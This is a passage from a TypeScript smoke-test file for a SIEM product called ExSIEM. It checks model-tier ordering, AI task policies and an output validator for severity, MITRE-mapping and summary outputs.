  assertEq(tierIndex("gpu_large"), 3, "gpu_large index 3");
  assertEq(tierIndex("enterprise_large"), 4, "enterprise_large index 4");
  assertEq(tierIndex("remote_managed"), 5, "remote_managed index 5");
  assertEq(tierIndex("unknown_tier"), 6, "unknown tier gets sentinel index 6");

  // Tier comparison works correctly for routing
  assert(tierIndex("gpu_small") > tierIndex("cpu_small"), "gpu_small > cpu_small");
  assert(tierIndex("enterprise_large") > tierIndex("gpu_large"), "enterprise_large > gpu_large");
  assert(tierIndex("cpu_small") < tierIndex("remote_managed"), "cpu_small < remote_managed");
}

// ── Test 10: AI Harness — Task Policies ──────────────────────────────────────

async function testAiHarnessTaskPolicies() {
  section("AI Harness — Task Policies");

  const { DEFAULT_TASK_POLICIES } = await import("../server/aiTaskPolicies");

  // All 9 task types present
  const types = Object.keys(DEFAULT_TASK_POLICIES);
  assertEq(types.length, 9, "9 default task policies present");

  const expectedTypes = [
    "log_parse", "source_classify", "severity_score", "mitre_map",
    "ioc_enrichment", "attack_chain_reasoning", "executive_summary",
    "false_positive_review", "anomaly_detection",
  ];
  for (const t of expectedTypes) {
    assert(t in DEFAULT_TASK_POLICIES, `${t} policy exists`);
  }

  // Confidence thresholds are in valid range
  for (const [name, policy] of Object.entries(DEFAULT_TASK_POLICIES)) {
    assert(
      policy.confidenceThreshold >= 0.5 && policy.confidenceThreshold <= 1.0,
      `${name} confidenceThreshold in [0.5, 1.0]`
    );
  }

  // High-risk tasks require stronger models
  const acr = DEFAULT_TASK_POLICIES["attack_chain_reasoning"];
  const lp = DEFAULT_TASK_POLICIES["log_parse"];
  const { tierIndex } = await import("../server/aiHarnessProfiler");
  assert(
    tierIndex(acr.minimumTier) > tierIndex(lp.minimumTier),
    "attack_chain_reasoning requires stronger minimum tier than log_parse"
  );

  // attack_chain_reasoning and executive_summary don't require JSON
  assertEq(DEFAULT_TASK_POLICIES["attack_chain_reasoning"].requireJson, false, "attack_chain_reasoning requireJson=false");
  assertEq(DEFAULT_TASK_POLICIES["executive_summary"].requireJson, false, "executive_summary requireJson=false");

  // Structured tasks require JSON
  assertEq(DEFAULT_TASK_POLICIES["severity_score"].requireJson, true, "severity_score requireJson=true");
  assertEq(DEFAULT_TASK_POLICIES["mitre_map"].requireJson, true, "mitre_map requireJson=true");
}

// ── Test 11: AI Harness — Output Validator ────────────────────────────────────

async function testAiHarnessOutputValidator() {
  section("AI Harness — Output Validator");

  const { validateOutput, buildSchemaRetryPrompt } = await import("../server/aiOutputValidator");

  const basePolicy = {
    taskType: "severity_score",
    defaultStrategy: "confidence_based",
    minimumTier: "gpu_small",
    preferredTier: "gpu_medium",
    maxTier: "gpu_large",
    confidenceThreshold: 0.80,
    requireJson: true,
    maxRetries: 2,
    timeoutSeconds: 60,
    escalateOnInvalidJson: true,
    escalateOnLowConfidence: true,
    escalateOnTimeout: true,
    isEnabled: true,
  };

  // Valid severity_score JSON
  const goodJson = JSON.stringify({
    severity: 8,
    confidence: 0.92,
    reason: "Lateral movement detected",
    recommended_action: "Isolate host",
  });
  const good = validateOutput("severity_score", goodJson, basePolicy);
  assertEq(good.valid, true, "Valid severity_score JSON passes");
  assertEq(good.confidence, 0.92, "Confidence extracted from JSON");
  assertEq(good.requiresEscalation, false, "No escalation needed for high-confidence valid output");

  // Missing required field
  const missingField = JSON.stringify({ severity: 7, confidence: 0.85 });
  const bad1 = validateOutput("severity_score", missingField, basePolicy);
  assertEq(bad1.valid, false, "Missing reason/recommended_action fails validation");
  assertEq(bad1.retryWithSchemaPrompt, true, "Invalid JSON output triggers schema retry");

  // Out-of-range severity
  const badSeverity = JSON.stringify({
    severity: 15,
    confidence: 0.9,
    reason: "x",
    recommended_action: "y",
  });
  const bad2 = validateOutput("severity_score", badSeverity, basePolicy);
  assertEq(bad2.valid, false, "Out-of-range severity (15) fails validation");

  // Empty output
  const empty = validateOutput("severity_score", "", basePolicy);
  assertEq(empty.valid, false, "Empty output fails validation");
  assertEq(empty.requiresEscalation, true, "Empty output requires escalation");

  // JSON in markdown code block
  const markdownJson = "```json\n" + goodJson + "\n```";
  const md = validateOutput("severity_score", markdownJson, basePolicy);
  assertEq(md.valid, true, "JSON inside markdown code block is extracted and validated");

  // MITRE map — valid
  const mitreJson = JSON.stringify({
    tactics: ["TA0002", "TA0005"],
    techniques: ["T1059", "T1055.001"],
    confidence: 0.88,
  });
  const mitrePol = { ...basePolicy, taskType: "mitre_map" };
  const mitreResult = validateOutput("mitre_map", mitreJson, mitrePol);
  assertEq(mitreResult.valid, true, "Valid MITRE map JSON passes");

  // MITRE map — bad technique format
  const mitreBadTech = JSON.stringify({
    tactics: ["TA0002"],
    techniques: ["TXXX-INVALID"],
    confidence: 0.88,
  });
  const mitreBad = validateOutput("mitre_map", mitreBadTech, mitrePol);
  assertEq(mitreBad.valid, false, "Invalid MITRE technique format fails validation");

  // Free-text executive_summary (no JSON required)
  const summaryPol = { ...basePolicy, taskType: "executive_summary", requireJson: false };
  const longSummary = "This incident involved lateral movement across three servers. " +
    "The threat actor exploited CVE-2024-1234 to gain initial access and pivoted using pass-the-hash. " +
    "Immediate isolation of affected hosts is recommended.";
  const summaryResult = validateOutput("executive_summary", longSummary, summaryPol);
  assertEq(summaryResult.valid, true, "Long executive summary passes");

  const shortSummary = validateOutput("executive_summary", "Too short.", summaryPol);
  assertEq(shortSummary.valid, false, "Short executive summary (<100 chars) fails");

  // Confidence regex fallback from raw text
  const rawWithConf = 'The model assessed this as high severity. "confidence": 0.87';
  const confResult = validateOutput("executive_summary", rawWithConf, summaryPol);
  assert(confResult.confidence > 0.8, "Confidence extracted via regex from raw text");

  // Schema retry prompts exist for all JSON tasks
  for (const task of ["severity_score", "mitre_map", "log_parse", "source_classify", "false_positive_review"]) {
    const prompt = buildSchemaRetryPrompt(task);
    assert(prompt.length > 20, `Schema retry prompt exists for ${task}`);
    assert(prompt.includes("JSON"), `Schema retry prompt mentions JSON for ${task}`);
  }
}

async function main() {
  console.log("═══════════════════════════════════════════════════");
  console.log("  ExSIEM Smoke Tests v0.3.0");
  console.log("═══════════════════════════════════════════════════");

  try {
    await testMitrePatterns();
    await testLogParsers();
    await testSmartScore();
    await testArtifactRelevance();
    await testAgenticAIParser();
    await testOutOfBoxRules();
    await testExQL();
    await testBLADE();
    await testThreatIntelHub();
    await testAiHarnessProfiler();
    await testAiHarnessTaskPolicies();
    await testAiHarnessOutputValidator();
  } catch (err: any) {
    console.error(`\n💥 Test crashed: ${err.message}`);
    console.error(err.stack);
    process.exit(2);
  }

  console.log("\n═══════════════════════════════════════════════════");
  console.log(`  Results: ${passed} passed, ${failed} failed`);
  console.log("═══════════════════════════════════════════════════");

  if (failures.length > 0) {
    console.log("\nFailures:");
    failures.forEach(f => console.log(`  ❌ ${f}`));
    process.exit(1);
  }

  console.log("\n✅ All tests passed!");
  process.exit(0);
}

main();
